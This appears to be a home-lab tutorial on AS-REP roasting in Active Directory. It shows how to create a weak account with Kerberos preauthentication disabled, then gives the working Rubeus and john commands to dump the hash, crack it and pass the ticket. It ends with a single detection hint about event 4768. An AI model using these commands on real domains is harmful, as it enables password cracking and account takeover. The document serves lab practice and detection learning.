<details><summary>Setting up account for ASREP Roast</summary>


1) Create a User account in Active Directory, with a weak password like P@ssw0rd  
2) Launch Active Directory Users and Computers  
3) Click View > Advanced Features  
4) Right click user account > click Properties > click Account tab > **tick "Do not require Kerberos preauthentication"** > click OK  

  
</details>

<details><summary>Attacking accounts via ASREP Roast</summary>


1. Roast all ASREP roastable accounts using Rubeus

`rubeus.exe asreproast /simple /nowrap`


2. Copy out hash and move to Kali:

`nano asrep`

`Right click to paste hash`
    
`Ctrl + X > Y > Enter`  
  
`john --format=krb5asrep --wordlist=<your wordlist> asrep`

`sample wordlists are generally in /usr/share/wordlists`  
  
3. Copy password from john output, and utilize Rubeus to ask for a TGT, then pass the ticket.

`rubeus.exe asktgt /user:<username> /password:<password> /ptt`
  
  
4. Check that ticket is successfully imported  

  
`klist`
  
  
</details>

<details><summary>Detecting ASREP Roasting</summary>


1. ASREPRoasting with will generate a 4768 event with RC4 encryption and a preauth type of 0.

</details>